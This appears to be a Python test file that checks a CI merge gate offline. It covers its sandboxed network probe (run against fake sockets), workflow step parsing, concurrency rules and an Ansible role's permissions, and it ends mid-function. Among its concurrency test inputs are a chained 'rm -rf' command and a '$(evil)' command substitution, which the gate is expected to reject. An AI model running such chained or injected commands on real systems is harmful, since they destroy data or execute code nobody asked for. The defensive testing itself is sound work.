"""Offline: the merge gate, the lead's integration path, the pre-push hook and Make's default goal (TASK-064).

Runs scripts/merge-gate.sh and scripts/lead-integrate.sh only against toy repositories in a temporary directory,
with stubs for sudo, systemd-run, pgrep, the gate, the harness and the remote (a local bare repository); nothing
leaves the machine, no unit is started and no account is switched.
"""
from __future__ import annotations

import getpass
import atexit
import grp
import hashlib
import contextlib
import errno
import importlib.util
import io
import ipaddress
import json
import os
from pathlib import Path
import pwd
import re
import shutil
import signal
import struct
import subprocess
import sys
import tarfile
import tempfile
import textwrap
import time
import types
import zipfile
from unittest import mock

import yaml

ROOT = Path(__file__).resolve().parents[1]
sys.path.append(str(ROOT / "tests/fixtures"))  # last: nothing there shadows another module
import budget  # noqa: E402 - the workers a pool may start: TEST_JOBS or the granted CPUs (TASK-118)
import reaper  # noqa: E402 - every process a check starts ends with the check (TASK-122)
GATE = ROOT / "scripts/merge-gate.sh"
STEPS = ROOT / "scripts/merge-gate-steps.py"
INTEGRATE = ROOT / "scripts/lead-integrate.sh"
HOOK = ROOT / ".githooks/pre-push"
INSTALL_HOOKS = ROOT / "scripts/install-hooks.sh"
ROLE = ROOT / "ansible/roles/agent_worker"


def check_network_probe():
    """The role's network proof (files/gate-network-probe.py): it covers every denied range, counts only EPERM (or a
    TCP timeout on loopback) as filtered, needs a public resolver from the unit's resolv.conf to answer and the hosts
    file to be what glibc uses, the resolver stub filtered and its varlink socket unreachable, and fails otherwise.
    Real sockets here go to loopback only."""
    M = load_steps_module()
    path = ROLE / "files/gate-network-probe.py"
    text = path.read_text()
    assert "%" not in text and "$" not in text, "passed inline to systemd-run: no specifier or variable characters"
    spec = importlib.util.spec_from_file_location("gate_network_probe", path)
    P = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(P)
    deny = [ipaddress.ip_network(p) for p in M.GATE_NETWORK["deny"]]
    targets = [(ipaddress.ip_address(a), required) for a, required in P.UDP_TARGETS]

    def denied(address):
        mapped = getattr(address, "ipv4_mapped", None)
        return any((mapped or address) in net for net in deny)
    for address, _ in targets:
        assert denied(address), f"probe target {address} is not denied"
    for net in deny:
        assert any(address in net for address, _ in targets), f"no probe target in the denied {net}"
    assert all(required for address, required in targets if address.version == 4), "every IPv4 target is required"
    assert ("::ffff:127.0.0.1", True) in P.UDP_TARGETS and ("127.0.0.53", True) in P.UDP_TARGETS
    assert ("127.0.0.53", 53) in P.TCP_LOOPBACK and any(a == "127.0.0.53" and p != 53 for a, p in P.TCP_LOOPBACK)
    real = P.socket

    class Fake:
        send_error = connect_error = varlink_error = None  # the exception each call raises (None: it succeeds)
        sent = []

        def __init__(self, family, kind):
            if family == real.AF_PACKET:
                raise OSError(errno.EAFNOSUPPORT, "no")
            self.family, self.reply = family, None

        def __enter__(self):
            return self

        def __exit__(self, *_):
            self.close()

        def settimeout(self, _):
            pass

        def setsockopt(self, *_):
            pass

        def close(self):
            pass

        def sendto(self, data, where):
            Fake.sent.append(where)
            if where[1] == 53 and where[0] in ("1.1.1.1", "9.9.9.9"):
                self.reply = data[:2] + bytes([0x81, 0x80]) + data[4:]
                return len(data)
            if Fake.send_error:
                raise Fake.send_error
            return len(data)

        def recv(self, _):
            return self.reply

        def connect(self, where):
            if self.family == real.AF_UNIX:
                if Fake.varlink_error:
                    raise Fake.varlink_error
                return
            if Fake.connect_error:
                raise Fake.connect_error

    def getaddrinfo(name, _port):
        table = {"pypi.org": ["151.101.0.223"], "git.doku-lab.net": ["192.0.2.31", "2001:db8::31"]}
        if name not in table:
            raise OSError("no such name")
        return [(None, None, None, "", (a, 0)) for a in table[name]]

    P.socket = types.SimpleNamespace(socket=Fake, timeout=real.timeout, AF_INET=real.AF_INET, AF_INET6=real.AF_INET6,
                                     AF_UNIX=real.AF_UNIX, AF_PACKET=real.AF_PACKET, SOCK_DGRAM=real.SOCK_DGRAM,
                                     SOCK_STREAM=real.SOCK_STREAM, SOL_SOCKET=real.SOL_SOCKET,
                                     SO_BROADCAST=real.SO_BROADCAST, getaddrinfo=getaddrinfo)
    with tempfile.TemporaryDirectory() as tmp:
        resolv, hosts = Path(tmp) / "resolv.conf", Path(tmp) / "hosts"
        resolv.write_text("# gate\nnameserver 1.1.1.1\nnameserver 9.9.9.9\noptions edns0\n")
        hosts.write_text("127.0.0.1 localhost\n::1 localhost ip6-localhost\n192.0.2.31 git.doku-lab.net\n"
                         "2001:db8::31 git.doku-lab.net\n")
        P.RESOLV, P.HOSTS = str(resolv), str(hosts)
        try:
            for error, expected in [(PermissionError(errno.EPERM, "x"), "filtered"),
                                    (PermissionError(errno.EACCES, "x"), "error EACCES"),
                                    (OSError(errno.ENETUNREACH, "x"), "unroutable"), (None, "sent"),
                                    (OSError(errno.EIO, "x"), "error EIO")]:
                Fake.send_error = error
                assert P.udp("10.0.0.1") == expected, (error, expected)
            for error, expected in [(PermissionError(errno.EPERM, "x"), "filtered"), (TimeoutError(), "filtered"),
                                    (real.timeout(), "filtered"), (ConnectionRefusedError(), "refused"),
                                    (PermissionError(errno.EACCES, "x"), "error EACCES"), (None, "connected")]:
                Fake.connect_error = error
                assert P.tcp("127.0.0.53", 53) == expected, (error, expected)
            assert P.dns_query("1.1.1.1") == "answered"

            def run(*extra):
                out = io.StringIO()
                with contextlib.redirect_stdout(out):
                    rc = P.main(extra)
                return rc, out.getvalue().splitlines()

            Fake.send_error, Fake.connect_error = PermissionError(errno.EPERM, "x"), TimeoutError()
            Fake.varlink_error = FileNotFoundError(errno.ENOENT, "x")
            Fake.sent = []
            rc, lines = run("198.51.100.7", "2001:db8::99")
            assert rc == 0 and lines[-1] == "network-ok", lines
            assert ("198.51.100.7", P.PORT) in Fake.sent and ("2001:db8::99", P.PORT) in Fake.sent, "extra targets"
            for broken, needle in ((lambda: setattr(Fake, "send_error", None), "udp 127.0.0.1 sent"),
                                   (lambda: setattr(Fake, "connect_error", ConnectionRefusedError()), "tcp 127.0.0.53:53 refused"),
                                   (lambda: setattr(Fake, "varlink_error", None), "varlink socket is reachable"),
                                   (lambda: resolv.write_text("nameserver 127.0.0.53\n"), "public resolvers only"),
                                   (lambda: hosts.write_text("192.0.2.99 git.doku-lab.net\n"), "hosts file's addresses")):
                Fake.send_error, Fake.connect_error = PermissionError(errno.EPERM, "x"), TimeoutError()
                Fake.varlink_error = FileNotFoundError(errno.ENOENT, "x")
                resolv.write_text("nameserver 1.1.1.1\n")
                hosts.write_text("192.0.2.31 git.doku-lab.net\n2001:db8::31 git.doku-lab.net\n")
                broken()
                rc, lines = run()
                assert rc == 1 and needle in lines[-1], (needle, lines)
        finally:
            P.socket = real
    # Unfiltered, on loopback only: not filtered, and said so.
    if os.environ.get(M.NO_LOOPBACK_ENV) == "1":  # the gate's own steps unit: loopback is denied and the probe says so
        assert P.udp("127.0.0.1") == "filtered" and P.tcp("127.0.0.1", P.PORT, 2.0) == "filtered"
    else:
        assert P.udp("127.0.0.1") == "sent" and P.tcp("127.0.0.1", P.PORT, 2.0) in ("refused", "connected")
    subprocess.run([sys.executable, "-I", "-c", f"compile(open({str(path)!r}).read(), 'probe', 'exec')"], check=True)


def check_unit_network(M):
    """--unit-network: the steps unit's properties, resolv.conf and hosts, with the resolved hosts allowed and this
    host's global IPv6 addresses and the site's public IPv4 denied; refusals; the public IPv4 from a TXT answer."""
    with tempfile.TemporaryDirectory() as tmp:
        tmp = Path(tmp)
        (tmp / "bin").mkdir()
        (tmp / "bin/getent").write_text(GETENT_STUB)
        (tmp / "bin/getent").chmod(0o755)
        (tmp / "if_inet6").write_text(IF_INET6)
        env = dict(os.environ, PATH=f"{tmp / 'bin'}:{os.environ['PATH']}", MERGE_GATE_PUBLIC_IPV4="198.51.100.7",
                   MERGE_GATE_IF_INET6=str(tmp / "if_inet6"), GETENT_FAIL=str(tmp / "getent.fail"))
        out = tmp / "net"
        result = subprocess.run([sys.executable, "-I", str(STEPS), "--unit-network", str(out)], env=env,
                                capture_output=True, text=True)
        assert result.returncode == 0, result
        lines = result.stdout.splitlines()
        props = [line for line in lines if not line.startswith("target=")]
        assert props == (out / "props").read_text().splitlines()
        assert [line for line in lines if line.startswith("target=")] == ["target=2001:db8::99", "target=198.51.100.7"]
        assert props[:len(M.GATE_NETWORK["inaccessible"])] == [f"InaccessiblePaths={p}" for p in M.GATE_NETWORK["inaccessible"]]
        assert f"IPAddressDeny={' '.join(M.GATE_NETWORK['deny'])} 2001:db8::99/128 198.51.100.7/32" in props
        assert "IPAddressAllow=192.0.2.31/32 2001:db8::31/128" in props
        assert not any("127.0.0.53" in p for p in props), "nothing on loopback is allowed"
        assert f"BindReadOnlyPaths={out}/resolv.conf:/etc/resolv.conf" in props
        assert f"BindReadOnlyPaths={out}/hosts:/etc/hosts" in props and f"Environment={M.NO_LOOPBACK_ENV}=1" in props
        assert [l.split()[1] for l in (out / "resolv.conf").read_text().splitlines() if l.startswith("nameserver")] \
            == list(M.GATE_NETWORK["resolvers"])
        hosts = (out / "hosts").read_text()
        assert "192.0.2.31 git.doku-lab.net\n" in hosts and "2001:db8::31 git.doku-lab.net\n" in hosts
        (tmp / "getent.fail").write_text("")
        result = subprocess.run([sys.executable, "-I", str(STEPS), "--unit-network", str(tmp / "net2")], env=env,
                                capture_output=True, text=True)
        assert result.returncode == 1 and "cannot resolve git.doku-lab.net" in result.stderr, result
        (tmp / "getent.fail").unlink()
        for odd in ("relative/dir", "/tmp/with space", "/tmp/colon:dir"):
            result = subprocess.run([sys.executable, "-I", str(STEPS), "--unit-network", odd], env=env,
                                    capture_output=True, text=True)
            assert result.returncode == 1 and "not a plain absolute path" in result.stderr, (odd, result)
    # The site's public IPv4 from Cloudflare's whoami TXT answer (class CH), parsed without any network here.
    question = b"\x06whoami\x0acloudflare\x00" + struct.pack(">HH", 16, 3)

    class Whoami:
        def __init__(self, *_):
            self.query = None

        def __enter__(self):
            return self

        def __exit__(self, *_):
            pass

        def settimeout(self, _):
            pass

        def sendto(self, data, where):
            assert where == ("1.1.1.1", 53) and data.endswith(question)
            self.query = data

        def recv(self, _):
            txt = b"203.0.113.9"
            answer = b"\xc0\x0c" + struct.pack(">HHIH", 16, 3, 0, len(txt) + 1) + bytes([len(txt)]) + txt
            return self.query[:2] + b"\x81\x80" + struct.pack(">HHHH", 1, 1, 0, 0) + question + answer

    saved = os.environ.pop("MERGE_GATE_PUBLIC_IPV4", None)
    try:
        with mock.patch("socket.socket", Whoami):
            assert M._public_ipv4() == "203.0.113.9"
    finally:
        if saved is not None:
            os.environ["MERGE_GATE_PUBLIC_IPV4"] = saved

def load_steps_module():
    spec = importlib.util.spec_from_file_location("merge_gate_steps", STEPS)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


M = load_steps_module()


def run(cmd, cwd, env, check=True, stdin=None):
    result = subprocess.run(cmd, cwd=cwd, env=env, text=True, capture_output=True, input=stdin)
    if check and result.returncode != 0:
        raise AssertionError(f"{cmd} failed ({result.returncode}):\n{result.stdout}\n{result.stderr}")
    return result


def git(cwd, env, *args, check=True):
    return run(["git", *args], cwd, env, check=check).stdout.strip()


def toy_env(tmp: Path) -> dict:
    home = tmp / "home"
    home.mkdir(exist_ok=True)
    (home / ".gitconfig").write_text(textwrap.dedent("""\
        [user]
        \tname = Toy
        \temail = toy@example.invalid
        [init]
        \tdefaultBranch = main
        [advice]
        \tdetachedHead = false
        """))
    env = {k: v for k, v in os.environ.items() if not k.startswith(("GIT_", "MERGE_GATE", "LEAD_INTEGRATE"))}
    env.update(HOME=str(home), GIT_CONFIG_NOSYSTEM="1", MERGE_GATE_PYTHON=sys.executable,
               MERGE_GATE_TMPDIR=str(tmp), MERGE_GATE_TMPDIR_MAX="4096", LC_ALL="C",  # the toy gate opens no socket
               JOB_METRICS_URL="off")  # the run report's metric push: never from a test
    return env


def commit_all(repo, env, message):
    git(repo, env, "add", "-A")
    git(repo, env, "commit", "-q", "-m", message)
    return git(repo, env, "rev-parse", "HEAD")


def write_files(root: Path, files: dict):
    for path, text in files.items():
        (root / path).parent.mkdir(parents=True, exist_ok=True)
        (root / path).write_text(text)


# ── 1. the step parser against the real workflows, the tool pins and the role ────────────────────────────────
def check_real_workflows():
    workflow_dir = ROOT / M.WORKFLOW_DIR
    files = sorted(p.name for p in workflow_dir.glob("*.yml"))
    for name in files:
        assert (name in M.GATED) != (name in M.NOT_GATED), f"{name}: exactly one of GATED or NOT_GATED"
    integrate = INTEGRATE.read_text()
    for name, rule in M.NOT_GATED.items():
        assert name in files and len(rule["reason"]) > 20, name
        assert ("triggers" in rule) != ("on_sha256" in rule), name
        assert f".forgejo/workflows/{name}" in integrate, f"{name}: a candidate changing it is a gate change"
    for name in M.GATED:
        assert M.triggers_on_push_to_main(M.load(ROOT, name)), f"{name} is gated but does not run on a push to main"
    assert M.GATED == ("validate.yml", "harness-docs-validate.yml")

    steps = M.plan(ROOT)
    expected = []
    for name in M.GATED:
        for job in M.load(ROOT, name)["jobs"].values():
            expected += [(name, s) for s in job["steps"]]
    workflow_steps = [e for e in steps if e["action"] != "maps"]
    assert len(workflow_steps) == len(expected), "every workflow step appears in the plan exactly once"
    maps = [i for i, e in enumerate(steps) if e["action"] == "maps"]
    assert len(maps) == 1 and (steps[maps[0] - 1]["workflow"], steps[maps[0] - 1]["name"]) == M.MAPS_AFTER
    used_skips = set()
    for entry, (workflow, raw) in zip(workflow_steps, expected):
        assert entry["workflow"] == workflow and entry["name"] == raw["name"], (entry["name"], raw.get("name"))
        key = (workflow, raw["name"], M.step_digest(raw))
        key = M.SKIPS_NEXT.get(key, key)  # a reviewed new text on its way counts as the skip it stands for
        if key in M.SKIPS:
            used_skips.add(key)
            assert entry["action"] == "skip" and len(entry["reason"]) > 20, key
            # A skip only ever covers machine setup: a checkout action, or a run that installs into the system.
            text = raw.get("run", "")
            if (workflow, raw["name"]) in M.LOOPBACK_SKIPS:  # a check the steps unit cannot run: it needs loopback
                assert "loopback" in entry["reason"] and "127.0.0.0/8" in M.GATE_NETWORK["deny"], key
                continue
            assert "uses" in raw or any(m in text for m in ("apt-get install", "/usr/local/bin", "/opt/")), key
        else:
            assert entry["action"] == "run", key  # every step not explicitly skipped is run, with its own script
            script = raw["run"]
            for old, new in M.SUBSTITUTIONS.get(workflow, []):
                script = script.replace(old, new)
            assert entry["script"] == script, key
    assert used_skips == set(M.SKIPS), f"stale skips: {set(M.SKIPS) - used_skips}"
    # #588: the gate stands in php for the apt-get step under either text (tests/suricata-pfsense.py runs php-cli).
    (tools,) = [v[1] for k, v in M.SKIPS.items() if k[:2] == ("validate.yml", "Install validation tools")]
    assert "php" in tools, tools
    # A new text on its way stands for a skip of the same workflow and step under another digest, never for another one.
    for new, old in M.SKIPS_NEXT.items():
        assert old in M.SKIPS and new[:2] == old[:2] and new[2] != old[2] and re.fullmatch(r"[0-9a-f]{64}", new[2]), (new, old)
    # Only the gate sets MERGE_GATE_NO_LOOPBACK, and only the tests with a loopback case read it: a workflow or a
    # Makefile naming it would make CI skip those cases after the merge (lead-integrate.sh also flags an added one).
    named = set(subprocess.run(["git", "grep", "-l", "-I", "-e", M.NO_LOOPBACK_ENV, "--", ".", ":!docs/knowledge-map.*"],
                               cwd=ROOT, capture_output=True, text=True).stdout.split())
    assert named <= {"scripts/merge-gate-steps.py", "scripts/lead-integrate.sh", "tests/merge-gate.py",
                     "tests/garage.py", "tests/homepage-k3s.py", "tests/shared-clients.py",
                     "tests/windmill-netbox.py", "tests/sdk-release.py", "tests/versions.py", "tests/agent-browser.py",
                     "docs/guides/engineering-orchestration.md"}, named
    assert {"tests/garage.py"} <= named, named
    # The steps unit denies loopback: a test that listens on loopback must skip that case there. Every test file is
    # held to it, whether a step names it or reaches it through a Make target (the first real run failed on one that
    # a step ran through make).
    for path in sorted((ROOT / "tests").glob("*.py")):
        text = path.read_text()
        if path.name != "merge-gate.py" and re.search(r"\(\s*[\"']127\.0\.0\.1[\"']\s*,\s*0\s*\)", text):
            assert f'os.environ.get("{M.NO_LOOPBACK_ENV}") == "1"' in text, f"tests/{path.name} listens on loopback"
    for workflow, pairs in M.SUBSTITUTIONS.items():
        for old, _new in pairs:
            assert any(old in raw.get("run", "") for wf, raw in expected if wf == workflow), f"stale substitution {old}"
            assert not any(old in e.get("script", "") for e in steps), old
    validate = (workflow_dir / "validate.yml").read_text()
    scripts = "\n".join(e["script"] for e in steps if e["action"] == "run")
    for test in set(re.findall(r"tests/[a-z0-9_-]+\.py", validate)):
        assert test in scripts, test
    assert "tests/merge-gate.py" in scripts, "validate.yml runs this test"
    check_parts([raw for wf, raw in expected if wf == "validate.yml"])

    with tempfile.TemporaryDirectory() as out:
        M.emit(steps, Path(out))
        rows = [line.split("\t") for line in (Path(out) / "plan.tsv").read_text().splitlines()]
        run_rows = [r for r in rows if r[1] == "run"]
        assert len(run_rows) == sum(e["action"] == "run" for e in steps)
        assert len([r for r in rows if r[1] == "skip"]) == len(M.SKIPS)
        assert [r[1] for r in rows].count("maps") == 1
        for row, entry in zip(run_rows, [e for e in steps if e["action"] == "run"]):
            rendered = Path(row[3]).read_text()
            assert entry["script"] in rendered and all(f"export {k}=" in rendered for k in entry["env"]), row
        # concurrent.tsv names run rows only, each with its reason; every other step is a barrier.
        marked = dict(line.split("\t", 1) for line in (Path(out) / "concurrent.tsv").read_text().splitlines())
        assert set(marked) <= {r[0] for r in run_rows} and all(marked.values()), marked
        assert {r[0] for r in run_rows if M.concurrency(steps[int(r[0]) - 1])} == set(marked)
    listing = run([sys.executable, str(STEPS), "--root", str(ROOT), "--list"], ROOT, os.environ).stdout
    assert listing.count(" run  ") == len(run_rows) and listing.count(" skip ") == len(M.SKIPS)
    assert listing.count("[concurrent]") == len(marked)

    # Concurrency (TASK-112): what builds state for later steps stays a barrier, in order; the reviewed table holds no
    # stale entry; the offline checks overlap.
    by_name = {(e["workflow"], e["name"]): e for e in steps}
    for barrier in (("validate.yml", "Scan checked-out history without publishing findings"),
                    ("validate.yml", "Rebuild controller environment"),
                    ("validate.yml", "Install the pinned doku.infra collection with its checksum verified"),
                    ("validate.yml", "Check workspace whitespace"),
                    ("harness-docs-validate.yml", "Install the vendored harness")):
        assert M.concurrency(by_name[barrier]) is None, barrier
    assert not any(M.concurrency(e) for e in steps if e["action"] != "run")
    for key, reason in M.CONCURRENT_REVIEWED.items():
        entry = by_name.get(key[:2])
        assert entry and M.concurrency_digest(entry) == key[2], f"stale CONCURRENT_REVIEWED entry {key[:2]}"
        assert len(reason) > 20 and M.concurrency(entry).startswith("reviewed: "), key
    for name in ("Validate OpenTofu roots terraform/stacks/ci-runner and terraform/stacks/ci-runner-pool, runner playbook and Make guards offline",
                 "Test the guests' internal-name routing and the resolver probe offline"):
        assert M.concurrency(by_name[("validate.yml", name)]) == "offline checks only", name
    # Each part of this test and of the PostgreSQL backup test is a concurrent step of its own (TASK-112).
    parts = [e for e in steps if e["action"] == "run" and re.search(r"^(MERGE_GATE_TEST_PART|POSTGRESQL_BACKUP_PART)=", e["script"], re.M)]
    assert len(parts) == len(PARTS) + 3 and all(M.concurrency(e) == "offline checks only" for e in parts), \
        [(e["name"], M.concurrency(e)) for e in parts]
    # The rule itself: only check lines; anything else, a working directory or an edited reviewed step is a barrier.
    probe = {"workflow": "validate.yml", "job": "validate", "name": "probe", "action": "run", "digest": "0" * 64,
             "workdir": None, "env": {}}
    for script, ok in (("make x-check", True), ("set -euo pipefail\n.venv/bin/python tests/a.py\nmake b-check\n", True),
                       ("DB_PASSWORD=synthetic-ci-only docker-compose -f services/w/compose.yml config --quiet", True),
                       ("make setup-controller", False), ("make x-check; rm -rf /tmp/x", False),
                       (".venv/bin/python tests/a.py && make install", False), ("make x-check > out.txt", False),
                       ("make x-check $(evil)", False), ("", False), ("# only a comment", False)):
        assert bool(M.concurrency(dict(probe, script=script))) == ok, script
    assert M.concurrency(dict(probe, script="make x-check", workdir="sub")) is None
    terraform = by_name[("validate.yml", "Validate Terraform formatting and configuration")]
    assert M.concurrency(dict(terraform, script=terraform["script"] + "\ntrue")) is None, "an edited reviewed step is a barrier again"
    # The key covers what the step runs with: an environment variable gained at the workflow, job or step level (all
    # merged into the entry's env) or a working directory makes the reviewed step a barrier; the directory is checked
    # first.
    assert M.concurrency(dict(terraform, env={**terraform["env"], "TF_CLI_ARGS": "-x"})) is None, "env gained"
    assert M.concurrency(dict(terraform, workdir="terraform")) is None, "working directory gained"
    reviewed_key = ("validate.yml", terraform["name"], M.concurrency_digest(dict(terraform, workdir="terraform")))
    M.CONCURRENT_REVIEWED[reviewed_key] = "reviewed with its working directory"
    try:
        assert M.concurrency(dict(terraform, workdir="terraform")) is None, "a working directory is a barrier, reviewed or not"
    finally:
        del M.CONCURRENT_REVIEWED[reviewed_key]
    # From the workflow file: a job-level env added to validate.yml makes every reviewed step of that job a barrier.
    text = (ROOT / ".forgejo/workflows/validate.yml").read_text()
    assert text.count("\n    runs-on: homelab-iac\n") == 1, "one job in validate.yml"
    text = text.replace("\n    runs-on: homelab-iac\n", "\n    runs-on: homelab-iac\n    env:\n      GATE_REVIEW_PROBE: '1'\n")
    with tempfile.TemporaryDirectory() as probe_root:
        shutil.copytree(ROOT / ".forgejo", Path(probe_root) / ".forgejo")
        (Path(probe_root) / ".forgejo/workflows/validate.yml").write_text(text)
        probed = {(e["workflow"], e["name"]): e for e in M.plan(Path(probe_root))}
        for key in M.CONCURRENT_REVIEWED:
            assert M.concurrency(probed[key[:2]]) is None, f"{key[1]}: a job-level env gained keeps it concurrent"
    assert "TF_PLUGIN_CACHE_DIR=\"$terraform_data_root/plugin-cache\"" in terraform["script"]

    # Tool pins: the trusted table, the CI workflow and the role install the same files.
    role = yaml.safe_load((ROLE / "defaults/main.yml").read_text())["agent_gate_tools"]
    assert set(role) == set(M.TOOLS)
    for name, pin in M.TOOLS.items():
        assert pin["sha256"] in validate and pin["version"] in validate, name
        for key in ("version", "archive", "sha256"):
            assert role[name][key] == pin[key], (name, key)
        assert role[name].get("member") == pin.get("member") and role[name].get("tree") == pin.get("tree"), name
        assert role[name]["url"].startswith("https://") and pin["version"] in role[name]["url"], name


def order_of(tasks, name):
    return [t["name"] for t in tasks].index(name)


def check_role_providers(defaults, gate_tasks):
    """TASK-119: the role's provider mirror. The list comes from the gate's parser over the lock files, never from the
    role; each zip is the registry's, its published SHA-256 one of the lock files' zh hashes; everything is root-owned
    and read-only; the configuration is exactly what merge-gate.sh checks; what no lock file names is removed."""
    names = [t["name"] for t in gate_tasks]
    imported = next(t for t in gate_tasks if t.get("ansible.builtin.import_tasks") == "merge_gate_providers.yml")
    assert names.index(imported["name"]) == names.index("Install the gate's tools") + 1
    assert "agent_gate_provider_lock_roots" not in defaults and defaults["agent_gate_provider_candidate_roots"] == []
    assert defaults["agent_gate_provider_allow"] == []
    assert (ROOT / "ansible/roles/agent_worker").resolve().parents[2] == ROOT
    tasks = yaml.safe_load((ROLE / "tasks/merge_gate_providers.yml").read_text())
    by_name = {t["name"]: t for t in tasks}
    listing = by_name["List the providers the lock files name (the gate's parser, on the controller)"]
    # Main is the checkout the role runs from (its refs/heads/main), never a variable; candidates and the allowance follow.
    assert listing["ansible.builtin.command"]["argv"] == (
        "{{ [ansible_playbook_python, '-I', '-B', role_path ~ '/../../../scripts/merge-gate-steps.py', '--provider-locks',"
        " role_path ~ '/../../..'] + agent_gate_provider_candidate_roots"
        " + ['--max-new-versions', agent_gate_provider_max_new_versions | string]"
        " + (agent_gate_provider_allow | map('regex_replace', '^', '--allow-provider=') | list) }}")
    assert "loop" not in listing and listing["delegate_to"] == "localhost", "every root in one call: main first decides"
    former = by_name["Refuse the former list of lock roots (main is no longer a variable)"]["ansible.builtin.assert"]
    assert former["that"] == ["agent_gate_provider_lock_roots is not defined"]
    assert order_of(tasks, "Refuse the former list of lock roots (main is no longer a variable)") < order_of(tasks, listing["name"])
    assert defaults["agent_gate_provider_max_new_versions"] == M.MAX_NEW_VERSIONS == 2
    # The registry's providers.v1 is pasted after https://<host>: only a path on that host is accepted (finding 8).
    path_check = by_name["Require each provider API to be a path on the registry's own host"]["ansible.builtin.assert"]
    assert "item.value is match('^/[A-Za-z0-9._~-][A-Za-z0-9._~/-]*$')" in path_check["that"]
    assert order_of(tasks, "Require each provider API to be a path on the registry's own host") < order_of(
        tasks, "Ask the registry for the zip of each provider version and its published SHA-256")
    assert "gate runs" in (ROLE / "tasks/merge_gate_providers.yml").read_text(), "no apply during a gate run (finding 9)"
    assert "agent_gate_providers:" not in (ROLE / "defaults/main.yml").read_text(), "no version list in the role"
    ask = by_name["Ask the registry for the zip of each provider version and its published SHA-256"]["ansible.builtin.uri"]
    assert ask["url"].startswith("https://{{ item.host }}") and ask["url"].endswith(
        "{{ item.namespace }}/{{ item.type }}/{{ item.version }}/download/{{ item.platform | replace('_', '/') }}")
    bound = by_name["Require the registry's published SHA-256 to be one of the lock files' zh hashes"]["ansible.builtin.assert"]
    assert bound["that"] == ["(item.content | from_json).shasum in item.item.zh",
                             "(item.content | from_json).filename == item.item.zip",
                             "(item.content | from_json).download_url is match('https://')"]
    order = [t["name"] for t in tasks]
    download = by_name["Download each provider zip, checked against the registry's published SHA-256"]
    assert order.index("Require the registry's published SHA-256 to be one of the lock files' zh hashes") < order.index(download["name"])
    assert download["ansible.builtin.get_url"]["checksum"] == "sha256:{{ (item.content | from_json).shasum }}"
    assert download["ansible.builtin.get_url"]["dest"] == "{{ agent_gate_tools_dir }}/providers/{{ item.item.path }}"
    assert "ansible_check_mode" in download["when"]
    for task in tasks:
        for module in ("ansible.builtin.file", "ansible.builtin.get_url", "ansible.builtin.copy"):
            spec = task.get(module)
            if spec and spec.get("state") != "absent":
                assert spec["owner"] == "root" and spec["group"] == "root" and spec["mode"] in ("0755", "0644"), task["name"]
    prune = by_name["Remove every file no lock file names (a version Renovate replaced, anything else)"]
    assert prune["ansible.builtin.file"]["state"] == "absent" and "difference(agent_gate_providers" in prune["loop"]
    config = by_name["Write the gate's CLI configuration (filesystem mirror only, no `direct`; merge-gate.sh points "
                     "TF_CLI_CONFIG_FILE here)"]["ansible.builtin.copy"]
    assert config["dest"] == "{{ agent_gate_tools_dir }}/" + M.PROVIDERS_CONFIG
    tools_dir = defaults["agent_gate_tools_dir"]
    assert config["content"].replace("{{ agent_gate_tools_dir }}", tools_dir) == M.providers_config(
        Path(tools_dir) / M.PROVIDERS_DIR), "the role writes exactly the text merge-gate.sh accepts"


def check_role():
    defaults = yaml.safe_load((ROLE / "defaults/main.yml").read_text())
    main_tasks = yaml.safe_load((ROLE / "tasks/main.yml").read_text())
    gate_tasks = yaml.safe_load((ROLE / "tasks/merge_gate.yml").read_text())
    assert any(t.get("ansible.builtin.import_tasks") == "merge_gate.yml" for t in main_tasks)
    area = next(t["ansible.builtin.file"] for t in main_tasks if t.get("ansible.builtin.file", {}).get("path") == "{{ agent_worker_root }}")
    assert area["mode"] == "3770", "sticky work area: a worker cannot rename the lead's entries"
    user = next(t["ansible.builtin.user"] for t in gate_tasks if t.get("ansible.builtin.user", {}).get("name") == "{{ agent_gate_user }}")
    assert user["groups"] == [] and user["append"] is False and user["password_lock"] is True
    assert user["home"] == "{{ agent_gate_home }}" and user["shell"] == "/usr/sbin/nologin"
    files = {}
    for t in gate_tasks:
        spec = t.get("ansible.builtin.file", {})
        for path in t.get("loop", [spec.get("path")]) if spec.get("path") == "{{ item }}" else [spec.get("path")]:
            if path:
                files[path] = spec
    home = files["{{ agent_gate_home }}"]
    assert home["owner"] == "root" and home["mode"] == "0750", "the gate cannot write its own home"
    for path in ("{{ agent_gate_root }}", "{{ agent_gate_root }}/runs"):
        spec = files[path]
        assert (spec["owner"], spec["group"], spec["mode"]) == ("{{ agent_worker_lead }}", "{{ agent_gate_user }}", "2750"), path
    review = files["{{ agent_review_root }}"]
    assert (review["owner"], review["group"], review["mode"]) == ("{{ agent_worker_lead }}", "{{ agent_worker_group }}", "2750")
    text = (ROLE / "tasks/merge_gate.yml").read_text()
    tool_text = (ROLE / "tasks/merge_gate_tool.yml").read_text()
    assert "sudoers" not in text and "NOPASSWD" not in text, "the role grants no sudo right"
    assert 'checksum: "sha256:{{ item.value.sha256 }}"' in text
    assert defaults["agent_gate_user"] == "claude-gate" and defaults["agent_gate_root"] == "/srv/merge-gate"
    assert not defaults["agent_gate_root"].startswith(defaults["agent_worker_root"])
    # Check mode runs through on a fresh machine; pins converge; at.deny keeps its owner and mode.
    by_name = {t["name"]: t for t in gate_tasks}
    apt = by_name["Install what the gate and the role need (PyYAML for the plan, unzip for the tools, make for docs-maps)"]
    assert {"python3-yaml", "unzip", "make"} <= set(apt["ansible.builtin.apt"]["name"])
    assert "ansible_check_mode" in by_name["Download the gate's tools, each checked against its CI sha256"]["when"]
    at = by_name["Deny the gate at jobs"]["ansible.builtin.lineinfile"]
    assert at["create"] is False and "owner" not in at and "mode" not in at
    assert "creates:" not in tool_text and "versions/{{ agent_gate_tool.key }}" in tool_text
    check_role_providers(defaults, gate_tasks)
    integrate = INTEGRATE.read_text()
    for default in ("${MERGE_GATE_USER:-claude-gate}", "${MERGE_GATE_ROOT:-/srv/merge-gate}",
                    f"${{MERGE_GATE_TOOLS:-{defaults['agent_gate_tools_dir']}}}", "gate_runs=$gate_root/runs"):
        assert default in integrate, default
    # The role's proof starts a unit with every property lead-integrate.sh sets (values that are per run aside).
    proof_block = by_name["Prove the lead can start a sandboxed unit as the gate without a password"]
    assert proof_block["when"] == "not ansible_check_mode"
    proof = next(t["ansible.builtin.command"]["argv"] for t in proof_block["block"] if "ansible.builtin.command" in t)
    proof_props = {a.split("=")[0] for a in proof if "=" in a and not a.startswith("--")}
    unit_props = set(re.findall(r"-p ([A-Za-z]+)=", integrate))
